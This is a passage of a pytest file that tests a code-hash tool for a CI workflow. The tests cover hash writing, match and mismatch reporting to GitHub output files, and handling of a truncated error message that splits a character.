def test_javascript_without_impl_header_fails_and_writes_nothing(tmp_path):
    """A copy that lacks impl_header.py must not write a file without the code hash."""
    for module in ("render_hash.py", "regen_gate.py"):
        shutil.copy(TOOLS / module, tmp_path / module)
    (tmp_path / "x.js").write_text(PAIRS["javascript"][0], encoding="utf-8")
    command = [sys.executable, "-I", str(tmp_path / "render_hash.py"), "write", "--source", "x.js"]
    result = subprocess.run(
        [*command, "--language", "javascript", "--out", "render.sha256"], cwd=tmp_path, capture_output=True, text=True
    )
    assert result.returncode != 0
    assert not (tmp_path / "render.sha256").exists()


WORKFLOW_COPIES = ("render_hash.py", "regen_gate.py", "impl_header.py")


def _copy_run(tmp_path: Path, *args: str | bytes, lang: str = "C.UTF-8") -> subprocess.CompletedProcess[bytes]:
    """Run the copied script the way a workflow step does: isolated, with its outputs in files."""
    env = {
        "PATH": os.environ["PATH"],
        "LANG": lang,
        "LC_ALL": lang,
        "GITHUB_OUTPUT": str(tmp_path / "output"),
        "GITHUB_STEP_SUMMARY": str(tmp_path / "summary"),
    }
    command: list[str | bytes] = [sys.executable, "-I", str(tmp_path / "render_hash.py"), *args]
    return subprocess.run(command, cwd=tmp_path, env=env, capture_output=True)


@pytest.mark.parametrize("language", sorted(PAIRS))
def test_check_runs_as_the_workflow_ref_copy(tmp_path, language):
    """`check` from the three files a workflow copies, and nothing else of the repository.

    Every stop in impl-review and both fatal hash steps run this copy, so an
    import the copy cannot resolve would pass every in-package test and fail
    in production.
    """
    for module in WORKFLOW_COPIES:
        shutil.copy(TOOLS / module, tmp_path / module)
    generated, reviewed = PAIRS[language]
    (tmp_path / "rendered").write_text(generated, encoding="utf-8")
    (tmp_path / "head").write_text(reviewed, encoding="utf-8")
    assert _copy_run(tmp_path, "write", "--source", "rendered", "--language", language, "--out", "h").returncode == 0
    check = ["check", "--hash", "h", "--language", language, "--head", HEAD, "--comment-out", "body.md"]
    names = ["--spec-id", "scatter-basic", "--library", "matplotlib", "--pr-number", "7"]

    result = _copy_run(tmp_path, *check, "--source", "head", *names)
    assert result.returncode == 0, result.stderr.decode(errors="replace")
    assert (tmp_path / "output").read_text(encoding="utf-8") == MATCH_OUTPUT
    assert b"via=code form=two-line" in result.stdout

    (tmp_path / "output").unlink()
    (tmp_path / "other").write_text(reviewed + "\nx = 2\n", encoding="utf-8")
    result = _copy_run(tmp_path, *check, "--source", "other", *names)
    assert result.returncode == 0, result.stderr.decode(errors="replace")
    assert _outputs((tmp_path / "output").read_text(encoding="utf-8")) == {
        "status": "mismatch",
        "stop": "true",
        "cause": "mismatch",
        "retry": "false",
        "code": KEEP_CODE,
    }
    text = (tmp_path / "body.md").read_text(encoding="utf-8")
    assert "gh workflow run bulk-generate.yml -f specification_id=scatter-basic -f library=matplotlib" in text


@pytest.mark.parametrize("lang", ["C.UTF-8", "C"])
def test_a_fetch_error_cut_inside_a_character_still_stops(tmp_path, lang):
    """impl-review cuts the download's error at 300 bytes, which can split a character.

    The stray byte reaches the script as a surrogate. Written as it is, it
    crashes the check before any output exists, and a crashed check lets the
    review run.
    """
    for module in WORKFLOW_COPIES:
        shutil.copy(TOOLS / module, tmp_path / module)
    (tmp_path / "head").write_bytes(_python("pending"))
    check = ["check", "--hash", "absent", "--source", "head", "--language", "python", "--head", HEAD]
    result = _copy_run(
        tmp_path, *check, "--comment-out", "body.md", b"--fetch-error=ServiceException: caf\xc3", lang=lang
    )
    assert result.returncode == 0, result.stderr.decode(errors="replace")
    outputs = _outputs((tmp_path / "output").read_text(encoding="utf-8"))
    assert (outputs["stop"], outputs["cause"], outputs["retry"]) == ("true", "fetch", "true")
    assert b"::warning::render_hash status=unreadable" in result.stdout
    assert "ServiceException: caf" in (tmp_path / "body.md").read_text(encoding="utf-8")
